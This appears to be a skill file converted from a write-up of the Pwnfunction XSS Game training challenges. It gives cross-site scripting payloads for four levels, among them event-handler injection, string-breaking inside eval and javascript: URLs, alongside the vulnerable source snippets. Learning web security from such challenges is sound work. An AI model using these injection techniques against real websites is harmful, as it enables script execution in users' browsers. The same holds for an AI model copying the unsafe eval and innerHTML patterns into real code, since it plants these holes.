---
id: challenge-pwnfunction-xss-game-solutions-cf544b
name: Pwnfunction XSS Game solutions
description: My solution: https://sandbox.pwnfunction.com/warmups/ma-spaghet.html?somebody=onload=alert(1337)>
category: web
triggers: [pwnfunction xss game solutions, xss, unknown, pwnfunction, game, solutions]
tools: []
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-obsidian-74a21bc9648e
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Pwnfunction XSS Game solutions

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-obsidian-74a21bc9648e.json` (`TECH-931FEE7325BADF73`)
**Source validation:** `imported`

## When to use

- Pwnfunction XSS Game solutions
- xss
- Unknown

## Steps

### 1. Ma Spaghet!

My solution: https://sandbox.pwnfunction.com/warmups/ma-spaghet.html?somebody=onload=alert(1337)> Documented artifact: spaghet.innerHTML = (new URL(location).searchParams.get('somebody') || "Somebody") + " Toucha Ma Spaghet!"

### 2. Jefff

I tried concatenation where %2b is +: https://sandbox.pwnfunction.com/warmups/jefff.html?jeff=abc"%2b"xyz Then got a working payload: https://sandbox.pwnfunction.com/warmups/jefff.html?jeff="%2balert(1337)%2b" Intended solution: "-alert(1337)-" Documented artifact: let jeff = (new URL(location).searchParams.get('jeff') || "JEFFF") let ma = "" eval(`ma = "Ma name ${jeff}"`) setTimeout(_ => { maname.innerText = ma }, 1000)

### 3. Ugandan Knuckles

My solution (same as rxss-angles-encoded in portswigger): " autofocus onfocus="alert(1337) Intended solution: "onfocus=alert(1337) autofocus=" Documented artifact: let wey = (new URL(location).searchParams.get('wey') || "do you know da wey?"); wey = wey.replace(/[<>]/g, '') uganda.innerHTML = ``

### 4. Ricardo Milos

Spent a lot of time hacking the wrong parameter milos instead use ricardo. My solution: https://sandbox.pwnfunction.com/warmups/ricardo.html?ricardo=javascript:alert(1337) Intended solution: javascript:alert(1337) Documented artifact: ricardo.action = (new URL(location).searchParams.get('ricardo') || '#') setTimeout(_ => { ricardo.submit() }, 2000)

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
